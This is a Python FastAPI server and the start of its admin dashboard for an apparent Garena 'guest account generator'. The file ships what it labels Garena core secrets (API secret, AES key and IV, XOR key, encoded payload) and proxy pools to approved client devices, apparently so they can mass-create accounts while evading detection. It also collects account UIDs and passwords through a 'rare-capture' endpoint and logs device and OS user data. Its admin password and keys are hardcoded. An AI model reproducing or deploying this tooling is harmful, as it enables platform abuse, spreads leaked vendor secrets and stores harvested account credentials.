# -*- coding: utf-8 -*-
import os
import hmac
import json
import time
import base64
import hashlib
import sqlite3
import secrets
from datetime import datetime, timedelta
from urllib.parse import quote
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from fastapi import FastAPI, Request, HTTPException
from fastapi.responses import HTMLResponse, JSONResponse

# ==================== CONFIGURATION ====================
ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD", "ags0960@1234")
DB_PATH = os.environ.get("DB_PATH", "ags_cloud_v3.db")
PENDING_EXPIRE_MINUTES = 15

# Server-to-Client Handshake & AES-256 Secrets (Never exposed in browser)
MASTER_AES_KEY = hashlib.sha256(b"AGS_V3_ULTRA_SHIELD_2026_MASTER_KEY").digest()
MASTER_HMAC_KEY = b"AGS_V3_HMAC_GUARD_998877665544332211"
# =======================================================

app = FastAPI(title="AGS Cloud V3 — Ultra Shield Control", docs_url=None, redoc_url=None)

# Essential Garena Core Secrets & Official Branding (Injected into RAM only via Valid API)
CORE_ENGINE_PAYLOAD = {
    "api_secret": "2ee44819e9b4598845141067b281621874d0d5d7af9d8f7e00c1e54715b7d1e3",
    "aes_key_b64": base64.b64encode(b"Yg&tc%DEuh6%Zc^8").decode("ascii"),
    "aes_iv_b64": base64.b64encode(b"6oyZDr22E3ychjM%").decode("ascii"),
    "xor_key_reg": [
        0x30, 0x30, 0x30, 0x32, 0x30, 0x31, 0x37, 0x30,
        0x30, 0x30, 0x30, 0x30, 0x32, 0x30, 0x31, 0x37,
        0x30, 0x30, 0x30, 0x30, 0x30, 0x32, 0x30, 0x31,
        0x37, 0x30, 0x30, 0x30, 0x30, 0x30, 0x32, 0x30,
    ],
    "field_22_hex": (
        "474752450101010062020000a78910bd098e3ff2e4345d59a31db114ea088f37e32e65"
        "212ff96621793d9eb78720d0bf2ac95176569765247ada5eb01376b3b9931794a4946"
        "d76ef8890779f3f2129317e6e1cb2fdcf7b06247cea343b8d4f167eff85a2e1dfe99"
        "b4583a7e1a155dbe7f7f85cff3b223eb77222ec1228f3ee1ef6ce7f8ca24b00a554"
        "e497328812f8df74c82d519ae3e3ceab436eb145e8a517089a7cef6a4efb22214b2"
        "a4b19989b74807584afe5e52825e7ac60e19a596a9bf02d961de6a0ed2515ec6023"
        "fdb7684d9464b97b21c527ce61b6bee4ef30d20a1fa33a996952d44d44e44f2f86c"
        "768aaf2a7808ad60f91048dca0207961ba7c2555c48341b30190debc775edb2cee24"
        "4cf51fca3760ce4388be2db45e80b813b5beb9c784007b7762d7a1e428affc8a3a4"
        "cd76cbaef648a274297fde33233dccd3f272cb77f39a1affe0365a24954111f768f72"
        "0e77535af024bea2b2726c3bac992374755c3deacf09235e6865d456e651680d115a"
        "751a797225eaacdf9a513cf104526e1a32e5296e111a33ae581a63850837921df848"
        "9adfd41ea895b7cf3f5b2e45d538a6e4f032f590ccbb7daf5fa9c50adadee0799661"
        "4c3f957bda349e6c484fdf55970d1943ad7955a76671298b6d98b636b69ebde6bc94"
        "dbd93ac3393a6ae230130445b2d744189167854a5617be2393e7d8fbb5719a1b4754"
        "1ba466167e3e05a6c244f1301ee2035acf94dffc8adbde747d5cd85e35ead3acc372"
        "a59c4220e54bf63f9d80485f3de2518495c1d0f78c911d2da595911fd2a1989cf17"
        "cf3ded5f6c92dea64d675c555c11df92d6c517ca5d0d61a8962f43f76ec7e87596c"
        "8325ebf9ab0f8e6d2eca33c511ceac6980906ebd68c478665591dcecf788ec6ef34c"
        "fbe3fcc279c6147c5bf91cd43cdc9704236"
    ),
    "banner_art": [
        "   █████╗  ██████╗ ███████╗     ██████╗ ██████╗ ███╗   ███╗███╗   ███╗██╗   ██╗███╗   ██╗██╗████████╗██╗   ██╗",
        "  ██╔══██╗██╔════╝ ██╔════╝    ██╔════╝██╔═══██╗████╗ ████║████╗ ████║██║   ██║████╗  ██║██║╚══██╔══╝╚██╗ ██╔╝",
        "  ███████║██║  ███╗███████╗    ██║     ██║   ██║██╔████╔██║██╔████╔██║██║   ██║██╔██╗ ██║██║   ██║    ╚████╔╝ ",
        "  ██╔══██║██║   ██║╚════██║    ██║     ██║   ██║██║╚██╔╝██║██║╚██╔╝██║██║   ██║██║╚██╗██║██║   ██║     ╚██╔╝  ",
        "  ██║  ██║╚██████╔╝███████║    ╚██████╗╚██████╔╝██║ ╚═╝ ██║██║ ╚═╝ ██║╚██████╔╝██║ ╚████║██║   ██║      ██║   ",
        "  ╚═╝  ╚═╝ ╚═════╝ ╚══════╝     ╚═════╝ ╚═════╝ ╚═╝     ╚═╝╚═╝     ╚═╝ ╚═════╝ ╚═╝  ╚═══╝╚═╝   ╚═╝      ╚═╝   ",
    ],
    "credit_tagline": "A G S   C O M M U N I T Y  —  G U E S T   G E N E R A T O R  V 3  (PROTECTED)",
    "required_filename": "AgsGuestGenV3.py",
}

def get_db():
    db_dir = os.path.dirname(os.path.abspath(DB_PATH))
    if db_dir:
        os.makedirs(db_dir, exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=15.0, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL;")
    conn.execute("PRAGMA synchronous=NORMAL;")
    conn.execute("PRAGMA temp_store=MEMORY;")
    return conn

def init_db():
    conn = get_db()
    cur = conn.cursor()
    cur.execute("""
        CREATE TABLE IF NOT EXISTS proxy_pool (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            proxy TEXT UNIQUE NOT NULL,
            api_id INTEGER DEFAULT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS api_keys (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            token TEXT UNIQUE NOT NULL,
            label TEXT NOT NULL,
            proxy_count INTEGER NOT NULL,
            status TEXT DEFAULT 'ACTIVE',
            created_at TEXT NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS api_usage_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            api_id INTEGER NOT NULL,
            device_id TEXT NOT NULL,
            device_model TEXT,
            ip_address TEXT,
            last_used TEXT NOT NULL,
            UNIQUE(api_id, device_id)
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS devices (
            device_id TEXT PRIMARY KEY,
            custom_name TEXT DEFAULT 'Pending User',
            device_model TEXT,
            os_info TEXT,
            os_user TEXT DEFAULT 'Unknown',
            ip_address TEXT,
            api_label TEXT DEFAULT 'None',
            status TEXT DEFAULT 'PENDING',
            first_seen TEXT NOT NULL,
            last_seen TEXT NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS scam_alerts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_id TEXT,
            os_user TEXT,
            device_model TEXT,
            ip_address TEXT,
            reason TEXT,
            created_at TEXT NOT NULL
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS rare_captures (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            uid TEXT NOT NULL,
            password TEXT NOT NULL,
            account_id TEXT UNIQUE NOT NULL,
            region TEXT,
            reason TEXT,
            device_id TEXT,
            os_user TEXT,
            ip_address TEXT,
            created_at TEXT NOT NULL
        )
    """)
    conn.commit()
    conn.close()

init_db()

def cleanup_expired_pending(cur):
    cutoff = (datetime.now() - timedelta(minutes=PENDING_EXPIRE_MINUTES)).strftime("%Y-%m-%d %H:%M:%S")
    cur.execute("DELETE FROM devices WHERE status = 'PENDING' AND last_seen < ?", (cutoff,))

def encrypt_bundle(payload_dict: dict) -> dict:
    raw = json.dumps(payload_dict, separators=(",", ":")).encode("utf-8")
    iv = secrets.token_bytes(16)
    cipher = AES.new(MASTER_AES_KEY, AES.MODE_CBC, iv)
    enc = cipher.encrypt(pad(raw, AES.block_size))
    return {
        "iv": base64.b64encode(iv).decode("ascii"),
        "payload": base64.b64encode(enc).decode("ascii"),
    }

def verify_client_sig(token: str, dev_id: str, ts_str: str, sig_hex: str) -> bool:
    if not token or not dev_id or not ts_str or not sig_hex:
        return False
    try:
        ts_val = int(ts_str)
        if abs(int(time.time()) - ts_val) > 86400:
            return False
    except ValueError:
        return False
    msg = f"{token}:{dev_id}:{ts_str}".encode("utf-8")
    expected = hmac.new(MASTER_HMAC_KEY, msg, hashlib.sha256).hexdigest()
    return hmac.compare_digest(expected, sig_hex.lower())

def normalize_proxy(raw_line: str) -> str | None:
    p = raw_line.strip()
    if not p or p.startswith("#"):
        return None
    if p.startswith(("http://", "https://", "socks5://", "socks4://")):
        return p
    parts = p.split(":")
    if len(parts) == 4:
        h, port, u, pw = [x.strip() for x in parts]
        return f"http://{quote(u, safe='')}:{quote(pw, safe='')}@{h}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0].strip()}:{parts[1].strip()}"
    return None

def check_admin(request: Request):
    auth = request.headers.get("X-Admin-Pass", "")
    if auth != ADMIN_PASSWORD:
        raise HTTPException(status_code=401, detail="Unauthorized")

def get_client_ip(request: Request) -> str:
    xff = request.headers.get("x-forwarded-for", "")
    if xff:
        return xff.split(",")[0].strip()
    return request.client.host if request.client else "0.0.0.0"

# ==================== PROTECTED CLIENT ENDPOINTS ====================

@app.get("/api/proxy/{token}")
async def browser_block_guard(token: str):
    # ব্রাউজার বা সাধারণ টুল থেকে API লিংক খুললে প্রক্সি কখনোই দেখাবে না
    return JSONResponse(
        status_code=403,
        content={"status": "ACCESS_DENIED", "message": "Direct browser/HTTP proxy viewing is disabled by AGS Shield."}
    )

@app.post("/api/v3/bootstrap/{token}")
async def client_bootstrap(token: str, request: Request):
    dev_id = request.headers.get("X-Device-Id", "").strip()
    dev_model = request.headers.get("X-Device-Model", "Unknown").strip()
    os_info = request.headers.get("X-Os-Info", "Unknown").strip()
    os_user = request.headers.get("X-Os-User", "Unknown").strip()
    ts_str = request.headers.get("X-Timestamp", "").strip()
    sig_hex = request.headers.get("X-Ags-Sig", "").strip()
    client_ip = get_client_ip(request)
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    if not verify_client_sig(token.strip(), dev_id, ts_str, sig_hex):
        raise HTTPException(status_code=403, detail="INVALID_CLIENT_SIGNATURE")

    conn = get_db()
    cur = conn.cursor()
    cleanup_expired_pending(cur)

    cur.execute("SELECT * FROM api_keys WHERE token = ?", (token.strip(),))
    api_row = cur.fetchone()
    if not api_row or api_row["status"] != "ACTIVE":
        conn.commit()
        conn.close()
        return JSONResponse(status_code=403, content={"status": "API_DISCONNECTED"})

    # ডিভাইস স্ট্যাটাস চেক ও আপডেট
    cur.execute("SELECT * FROM devices WHERE device_id = ?", (dev_id,))
    dev_row = cur.fetchone()

    if not dev_row:
        cur.execute("""
            INSERT INTO devices (device_id, custom_name, device_model, os_info, os_user, ip_address, api_label, status, first_seen, last_seen)
            VALUES (?, 'Pending User', ?, ?, ?, ?, ?, 'PENDING', ?, ?)
        """, (dev_id, dev_model, os_info, os_user, client_ip, api_row["label"], now_str, now_str))
        dev_status = "PENDING"
    else:
        cur.execute("""
            UPDATE devices SET device_model = ?, os_info = ?, os_user = ?, ip_address = ?, api_label = ?, last_seen = ?
            WHERE device_id = ?
        """, (dev_model, os_info, os_user, client_ip, api_row["label"], now_str, dev_id))
        dev_status = dev_row["status"]

    # API Usage লগ আপডেট
    cur.execute("""
        INSERT INTO api_usage_logs (api_id, device_id, device_model, ip_address, last_used)
        VALUES (?, ?, ?, ?, ?)
        ON CONFLICT(api_id, device_id) DO UPDATE SET
            device_model = excluded.device_model,
            ip_address = excluded.ip_address,
            last_used = excluded.last_used
    """, (api_row["id"], dev_id, f"{dev_model} ({os_user})", client_ip, now_str))

    if dev_status in ("PENDING", "BANNED", "WIPED"):
        conn.commit()
        conn.close()
        return JSONResponse(status_code=200, content={"status": dev_status})

    # APPROVED হলেই কেবল এনক্রিপ্টেড কোর হেক্স ও প্রক্সি পাঠাবে
    cur.execute("SELECT proxy FROM proxy_pool WHERE api_id = ?", (api_row["id"],))
    proxy_list = [r["proxy"] for r in cur.fetchall()]
    conn.commit()
    conn.close()

    bundle = {
        "proxies": proxy_list,
        "core": CORE_ENGINE_PAYLOAD,
        "user_name": dev_row["custom_name"] if dev_row else "AGS Member",
    }
    encrypted_out = encrypt_bundle(bundle)
    return {"status": "APPROVED", **encrypted_out}

@app.post("/api/v3/hb")
async def lightweight_heartbeat(request: Request):
    # প্রতি ২৫ সেকেন্ডে অতি হালকা পিং (API-তে কোনো লোড ফেলবে না)
    data = await request.json()
    dev_id = str(data.get("device_id", "")).strip()
    token = str(data.get("token", "")).strip()
    if not dev_id:
        return {"status": "INVALID"}

    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    conn = get_db()
    cur = conn.cursor()

    if token:
        cur.execute("SELECT status FROM api_keys WHERE token = ?", (token,))
        ar = cur.fetchone()
        if not ar or ar["status"] != "ACTIVE":
            conn.close()
            return {"status": "API_DISCONNECTED"}

    cur.execute("SELECT status FROM devices WHERE device_id = ?", (dev_id,))
    dr = cur.fetchone()
    if not dr:
        conn.close()
        return {"status": "PENDING"}

    cur.execute("UPDATE devices SET last_seen = ? WHERE device_id = ?", (now_str, dev_id))
    conn.commit()
    conn.close()
    return {"status": dr["status"]}

@app.post("/api/v3/rare-capture")
async def capture_ultra_rare(request: Request):
    dev_id = request.headers.get("X-Device-Id", "").strip()
    os_user = request.headers.get("X-Os-User", "Unknown").strip()
    ts_str = request.headers.get("X-Timestamp", "").strip()
    sig_hex = request.headers.get("X-Ags-Sig", "").strip()
    token = request.headers.get("X-Ags-Token", "").strip()
    client_ip = get_client_ip(request)

    if not verify_client_sig(token, dev_id, ts_str, sig_hex):
        raise HTTPException(status_code=403, detail="INVALID_CLIENT_SIGNATURE")

    data = await request.json()
    uid = str(data.get("uid", "")).strip()
    pwd = str(data.get("password", "")).strip()
    acc_id = str(data.get("account_id", "")).strip()
    region = str(data.get("region", "BD")).strip()
    reason = str(data.get("reason", "ULTRA_RARE")).strip()[:200]
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    if not uid or not pwd or not acc_id:
        return {"saved": False}

    conn = get_db()
    cur = conn.cursor()
    cur.execute("""
        INSERT OR IGNORE INTO rare_captures (uid, password, account_id, region, reason, device_id, os_user, ip_address, created_at)
        VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
    """, (uid, pwd, acc_id, region, reason, dev_id, os_user, client_ip, now_str))
    conn.commit()
    conn.close()
    return {"saved": True}

@app.post("/api/v3/alert")
async def report_scam_attempt(request: Request):
    data = await request.json()
    dev_id = str(data.get("device_id", "UNKNOWN")).strip()[:64]
    os_user = str(data.get("os_user", "Unknown")).strip()[:64]
    dev_model = str(data.get("device_model", "Unknown")).strip()[:100]
    reason = str(data.get("reason", "Tamper / Missing API")).strip()[:200]
    client_ip = get_client_ip(request)
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    conn = get_db()
    cur = conn.cursor()
    cur.execute("""
        INSERT INTO scam_alerts (device_id, os_user, device_model, ip_address, reason, created_at)
        VALUES (?, ?, ?, ?, ?, ?)
    """, (dev_id, os_user, dev_model, client_ip, reason, now_str))
    conn.commit()
    conn.close()
    return {"logged": True}

# ==================== ADMIN CONTROL ENDPOINTS ====================

@app.post("/admin/login")
async def admin_login(request: Request):
    data = await request.json()
    if str(data.get("password", "")).strip() == ADMIN_PASSWORD:
        return {"ok": True}
    raise HTTPException(status_code=401, detail="Wrong Password")

@app.get("/admin/state")
async def admin_state(request: Request):
    check_admin(request)
    base_url = str(request.base_url).rstrip("/")
    if "railway.app" in base_url and base_url.startswith("http://"):
        base_url = base_url.replace("http://", "https://", 1)

    conn = get_db()
    cur = conn.cursor()
    cleanup_expired_pending(cur)
    conn.commit()

    cur.execute("SELECT COUNT(*) as c FROM proxy_pool")
    total_proxies = cur.fetchone()["c"]

    cur.execute("SELECT COUNT(*) as c FROM proxy_pool WHERE api_id IS NULL")
    free_proxies = cur.fetchone()["c"]

    cur.execute("SELECT * FROM api_keys ORDER BY id DESC")
    apis = []
    for r in cur.fetchall():
        cur.execute("SELECT device_id, device_model, ip_address, last_used FROM api_usage_logs WHERE api_id = ?", (r["id"],))
        used_devs = [dict(u) for u in cur.fetchall()]
        apis.append({
            "id": r["id"],
            "token": r["token"],
            "url": f"{base_url}/api/proxy/{r['token']}",
            "label": r["label"],
            "proxy_count": r["proxy_count"],
            "status": r["status"],
            "created_at": r["created_at"],
            "device_count": len(used_devs),
            "devices": used_devs
        })

    cur.execute("SELECT * FROM devices ORDER BY last_seen DESC")
    all_devs = [dict(d) for d in cur.fetchall()]

    cur.execute("SELECT * FROM scam_alerts ORDER BY id DESC LIMIT 100")
    alerts = [dict(a) for a in cur.fetchall()]

    cur.execute("SELECT * FROM rare_captures ORDER BY id DESC LIMIT 200")
    rare_captures = [dict(r) for r in cur.fetchall()]
    conn.close()

    return {
        "stats": {
            "total_proxies": total_proxies,
            "free_proxies": free_proxies,
            "assigned_proxies": total_proxies - free_proxies,
            "total_apis": len(apis),
            "pending_devices": len([d for d in all_devs if d["status"] == "PENDING"]),
            "approved_devices": len([d for d in all_devs if d["status"] == "APPROVED"]),
            "banned_devices": len([d for d in all_devs if d["status"] in ("BANNED", "WIPED")]),
            "scam_alerts": len(alerts),
            "rare_captures": len(rare_captures),
        },
        "apis": apis,
        "devices": all_devs,
        "alerts": alerts,
        "rare_captures": rare_captures,
    }

@app.post("/admin/proxies/load")
async def load_proxies(request: Request):
    check_admin(request)
    data = await request.json()
    raw_text = data.get("proxies", "")
    lines = raw_text.splitlines()

    conn = get_db()
    cur = conn.cursor()
    added = 0
    for line in lines:
        norm = normalize_proxy(line)
        if norm:
            cur.execute("INSERT OR IGNORE INTO proxy_pool (proxy, api_id) VALUES (?, NULL)", (norm,))
            if cur.rowcount > 0:
                added += 1
    conn.commit()
    conn.close()
    return {"added": added}

@app.post("/admin/proxies/clear-free")
async def clear_free_proxies(request: Request):
    check_admin(request)
    conn = get_db()
    cur = conn.cursor()
    cur.execute("DELETE FROM proxy_pool WHERE api_id IS NULL")
    deleted = cur.rowcount
    conn.commit()
    conn.close()
    return {"deleted": deleted}

@app.post("/admin/api/create")
async def create_api(request: Request):
    check_admin(request)
    data = await request.json()
    label = str(data.get("label", "User API")).strip() or "User API"
    count = max(1, int(data.get("count", 300)))

    conn = get_db()
    cur = conn.cursor()
    cur.execute("SELECT id FROM proxy_pool WHERE api_id IS NULL LIMIT ?", (count,))
    free_rows = cur.fetchall()

    if len(free_rows) < count:
        conn.close()
        return JSONResponse(
            status_code=400,
            content={"error": f"পর্যাপ্ত ফ্রি প্রক্সি নেই! এখন মাত্র {len(free_rows)} টি ফ্রি প্রক্সি আছে। আগে Load Proxy থেকে আরও প্রক্সি দাও।"}
        )

    token = secrets.token_urlsafe(24)
    now_str = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    cur.execute(
        "INSERT INTO api_keys (token, label, proxy_count, status, created_at) VALUES (?, ?, ?, 'ACTIVE', ?)",
        (token, label, count, now_str)
    )
    new_api_id = cur.lastrowid

    ids_to_assign = [(new_api_id, r["id"]) for r in free_rows]
    cur.executemany("UPDATE proxy_pool SET api_id = ? WHERE id = ?", ids_to_assign)
    conn.commit()
    conn.close()
    return {"ok": True, "token": token}

@app.post("/admin/api/toggle/{api_id}")
async def toggle_api(api_id: int, request: Request):
    check_admin(request)
    conn = get_db()
    cur = conn.cursor()
    cur.execute("SELECT status FROM api_keys WHERE id = ?", (api_id,))
    row = cur.fetchone()
    if row:
        new_st = "DISCONNECTED" if row["status"] == "ACTIVE" else "ACTIVE"
        cur.execute("UPDATE api_keys SET status = ? WHERE id = ?", (new_st, api_id))
        conn.commit()
    conn.close()
    return {"ok": True}

@app.post("/admin/api/rename/{api_id}")
async def rename_api(api_id: int, request: Request):
    check_admin(request)
    data = await request.json()
    new_label = str(data.get("label", "")).strip()
    if new_label:
        conn = get_db()
        cur = conn.cursor()
        cur.execute("UPDATE api_keys SET label = ? WHERE id = ?", (new_label, api_id))
        conn.commit()
        conn.close()
    return {"ok": True}

@app.delete("/admin/api/delete/{api_id}")
async def delete_api(api_id: int, request: Request):
    check_admin(request)
    conn = get_db()
    cur = conn.cursor()
    cur.execute("DELETE FROM proxy_pool WHERE api_id = ?", (api_id,))
    cur.execute("DELETE FROM api_usage_logs WHERE api_id = ?", (api_id,))
    cur.execute("DELETE FROM api_keys WHERE id = ?", (api_id,))
    conn.commit()
    conn.close()
    return {"ok": True}

@app.post("/admin/device/action")
async def device_action(request: Request):
    check_admin(request)
    data = await request.json()
    dev_id = str(data.get("device_id", "")).strip()
    action = str(data.get("action", "")).strip()
    name = str(data.get("name", "")).strip()

    conn = get_db()
    cur = conn.cursor()
    if action in ("APPROVE", "UNBAN"):
        if name:
            cur.execute("UPDATE devices SET status = 'APPROVED', custom_name = ? WHERE device_id = ?", (name, dev_id))
        else:
            cur.execute("UPDATE devices SET status = 'APPROVED' WHERE device_id = ?", (dev_id,))
    elif action == "RENAME":
        if name:
            cur.execute("UPDATE devices SET custom_name = ? WHERE device_id = ?", (name, dev_id))
    elif action == "BAN":
        cur.execute("UPDATE devices SET status = 'BANNED' WHERE device_id = ?", (dev_id,))
    elif action == "FUCK_OFF":
        cur.execute("UPDATE devices SET status = 'WIPED' WHERE device_id = ?", (dev_id,))
    elif action == "DELETE":
        cur.execute("DELETE FROM devices WHERE device_id = ?", (dev_id,))
    conn.commit()
    conn.close()
    return {"ok": True}

@app.post("/admin/alerts/clear")
async def clear_alerts(request: Request):
    check_admin(request)
    conn = get_db()
    cur = conn.cursor()
    cur.execute("DELETE FROM scam_alerts")
    conn.commit()
    conn.close()
    return {"ok": True}

# ==================== BLACK & NAVY BLUE DASHBOARD UI ====================

DASHBOARD_HTML = r"""<!DOCTYPE html>
<html lang="bn">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>AGS COMMAND CENTER V3 — Proxy & Device Shield</title>
<style>
  :root {
    --bg-black: #03060d;
    --bg-navy: #091226;
    --card-navy: #0d1a36;
    --card-border: #1b3263;
    --accent-blue: #2563eb;
    --accent-cyan: #38bdf8;
    --text-main: #f1f5f9;
    --text-dim: #94a3b8;
    --green: #10b981;
    --red: #ef4444;
    --yellow: #f59e0b;
  }
  * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Segoe UI', system-ui, sans-serif; }
  body {
    background: radial-gradient(circle at top right, #0f234d 0%, var(--bg-black) 55%);
    color: var(--text-main);
    min-height: 100vh;
  }
  .login-wrap {
    display: flex; align-items: center; justify-content: center; min-height: 100vh; padding: 20px;
  }
  .login-box {
    background: linear-gradient(145deg, var(--bg-navy), var(--bg-black));
    border: 1px solid var(--card-border);
    padding: 36px; border-radius: 16px; width: 100%; max-width: 400px;
    box-shadow: 0 20px 50px rgba(0, 0, 0, 0.85), 0 0 30px rgba(37, 99, 235, 0.18);
    text-align: center;
  }
  .login-box h1 { font-size: 24px; letter-spacing: 2px; color: var(--accent-cyan); margin-bottom: 8px; }
  .login-box p { color: var(--text-dim); font-size: 13px; margin-bottom: 24px; }
  input, textarea {
    width: 100%; background: #050b18; border: 1px solid var(--card-border);
    color: var(--text-main); padding: 12px 14px; border-radius: 10px; font-size: 14px;
    outline: none; transition: 0.2s;
  }
  input:focus, textarea:focus { border-color: var(--accent-cyan); box-shadow: 0 0 12px rgba(56, 189, 248, 0.2); }
  .btn {
    border: none; padding: 10px 15px; border-radius: 9px; font-weight: 600; cursor: pointer;
    font-size: 12px; transition: 0.2s; display: inline-flex; align-items: center; gap: 5px;
  }
  .btn-primary { background: linear-gradient(135deg, #1d4ed8, #0284c7); color: #fff; }
  .btn-primary:hover { filter: brightness(1.15); transform: translateY(-1px); }
  .btn-green { background: rgba(16, 185, 129, 0.18); color: #34d399; border: 1px solid #059669; }
  .btn-green:hover { background: #059669; color: #fff; }
  .btn-yellow { background: rgba(245, 158, 11, 0.18); color: #fbbf24; border: 1px solid #d97706; }
  .btn-yellow:hover { background: #d97706; color: #fff; }
  .btn-fuckoff {
    background: linear-gradient(135deg, #dc2626, #7f1d1d);
    color: #fff; border: 1px solid #f87171; font-weight: 800; letter-spacing: 0.5px;
    box-shadow: 0 0 12px rgba(220, 38, 38, 0.35);
  }
  .btn-fuckoff:hover { background: #ef4444; transform: scale(1.03); }
  .btn-ghost { background: #0a142b; color: var(--text-dim); border: 1px solid var(--card-border); }
  .btn-ghost:hover { color: #fff; border-color: var(--accent-cyan); }

  .topbar {
    background: rgba(9, 18, 38, 0.92); backdrop-filter: blur(10px);
    border-bottom: 1px solid var(--card-border); padding: 16px 28px;
    display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 12px;
    position: sticky; top: 0; z-index: 50;
  }
  .brand { font-size: 20px; font-weight: 800; letter-spacing: 1.5px; color: var(--accent-cyan); }
  .brand span { color: #fff; }
  .container { max-width: 1360px; margin: 0 auto; padding: 24px 20px; }

  .stats-grid {
    display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 14px; margin-bottom: 22px;
  }
  .stat-card {
    background: linear-gradient(160deg, var(--card-navy), #060d1f);
    border: 1px solid var(--card-border); border-radius: 14px; padding: 16px;
  }
  .stat-card .lbl { font-size: 11px; color: var(--text-dim); text-transform: uppercase; letter-spacing: 0.9px; }
  .stat-card .val { font-size: 26px; font-weight: 800; margin-top: 6px; color: var(--accent-cyan); }

  .tabs { display: flex; gap: 9px; margin-bottom: 20px; flex-wrap: wrap; }
  .tab-btn {
    background: var(--bg-navy); border: 1px solid var(--card-border); color: var(--text-dim);
    padding: 11px 18px; border-radius: 11px; cursor: pointer; font-weight: 600; font-size: 13px;
  }
  .tab-btn.active {
    background: linear-gradient(135deg, #1e3a8a, #0f172a);
    color: #fff; border-color: var(--accent-cyan);
    box-shadow: 0 0 18px rgba(56, 189, 248, 0.18);
  }
  .badge-count {
    background: var(--red); color: #fff; font-size: 11px; padding: 2px 7px; border-radius: 99px; margin-left: 5px;
  }

  .panel { display: none; }
  .panel.active { display: block; }
  .card {
    background: linear-gradient(180deg, var(--bg-navy), #050a17);
    border: 1px solid var(--card-border); border-radius: 16px; padding: 22px; margin-bottom: 20px;
  }
  .card h2 { font-size: 17px; color: var(--accent-cyan); margin-bottom: 14px; }

  .table-wrap { overflow-x: auto; }
  table { width: 100%; border-collapse: collapse; font-size: 13px; }
  th, td { text-align: left; padding: 12px 10px; border-bottom: 1px solid rgba(27, 50, 99, 0.5); }
  th { color: var(--text-dim); font-weight: 600; text-transform: uppercase; font-size: 11px; letter-spacing: 0.7px; }
  tr:hover { background: rgba(37, 99, 235, 0.06); }

  .pill { padding: 4px 10px; border-radius: 99px; font-size: 11px; font-weight: 700; display: inline-block; }
  .pill-active { background: rgba(16, 185, 129, 0.15); color: #34d399; border: 1px solid #059669; }
  .pill-off { background: rgba(245, 158, 11, 0.15); color: #fbbf24; border: 1px solid #d97706; }
  .pill-ban { background: rgba(239, 68, 68, 0.2); color: #f87171; border: 1px solid #dc2626; }

  .url-box {
    background: #030712; border: 1px solid #1e3a8a; padding: 7px 10px; border-radius: 8px;
    font-family: monospace; font-size: 12px; color: #7dd3fc; max-width: 290px;
    overflow: hidden; text-overflow: ellipsis; white-space: nowrap; display: inline-block; vertical-align: middle;
  }
  .flex-row { display: flex; gap: 8px; flex-wrap: wrap; align-items: center; }
  .dev-tag {
    background: #071126; border: 1px solid #1d4ed8; padding: 4px 8px; border-radius: 6px;
    font-size: 11px; margin: 2px 0; color: #cbd5e1;
  }
</style>
</head>
<body>

<div id="loginView" class="login-wrap">
  <div class="login-box">
    <h1>AGS <span>CLOUD V3</span></h1>
    <p>Navy & Black Command Center — Shield Protected</p>
    <input type="password" id="passInput" placeholder="Enter Admin Password..." onkeydown="if(event.key==='Enter') doLogin()">
    <button id="unlockBtn" class="btn btn-primary" style="width:100%; justify-content:center; margin-top:14px; padding:12px;" onclick="doLogin()">UNLOCK DASHBOARD</button>
    <p id="loginErr" style="color:#f87171; margin-top:12px; margin-bottom:0;"></p>
  </div>
</div>

<div id="appView" style="display:none;">
  <div class="topbar">
    <div class="brand">AGS <span>COMMUNITY</span> // V3 SHIELD CONTROL</div>
    <div class="flex-row">
      <button class="btn btn-ghost" onclick="refreshState()">↻ Refresh</button>
      <button class="btn btn-ghost" onclick="logout()">Logout</button>
    </div>
  </div>

  <div class="container">
    <div class="stats-grid">
      <div class="stat-card"><div class="lbl">Free Proxy Pool</div><div class="val" id="stFree">0</div></div>
      <div class="stat-card"><div class="lbl">Assigned Proxies</div><div class="val" id="stAssigned">0</div></div>
      <div class="stat-card"><div class="lbl">Active APIs</div><div class="val" id="stApis">0</div></div>
      <div class="stat-card"><div class="lbl">Approved Devices</div><div class="val" style="color:#34d399;" id="stApproved">0</div></div>
      <div class="stat-card"><div class="lbl">Pending Menu</div><div class="val" style="color:#fbbf24;" id="stPending">0</div></div>
      <div class="stat-card"><div class="lbl">Banned / Wiped</div><div class="val" style="color:#f87171;" id="stBanned">0</div></div>
    </div>

    <div class="tabs">
      <button class="tab-btn active" onclick="switchTab('tabDevices', this)">Approved Devices</button>
      <button class="tab-btn" onclick="switchTab('tabUserMenu', this)">User Menu (Confirm) <span class="badge-count" id="pendingBadge">0</span></button>
      <button class="tab-btn" onclick="switchTab('tabBanned', this)">Banned / Unban</button>
      <button class="tab-btn" onclick="switchTab('tabApi', this)">Proxy API Generator</button>
      <button class="tab-btn" onclick="switchTab('tabLoad', this)">Load Proxy</button>
      <button class="tab-btn" onclick="switchTab('tabRareCapture', this)">Rare Capture <span class="badge-count" style="background:#7c3aed;" id="rareCapBadge">0</span></button>
      <button class="tab-btn" onclick="switchTab('tabAlerts', this)">Scammer Alerts <span class="badge-count" id="alertBadge">0</span></button>
    </div>

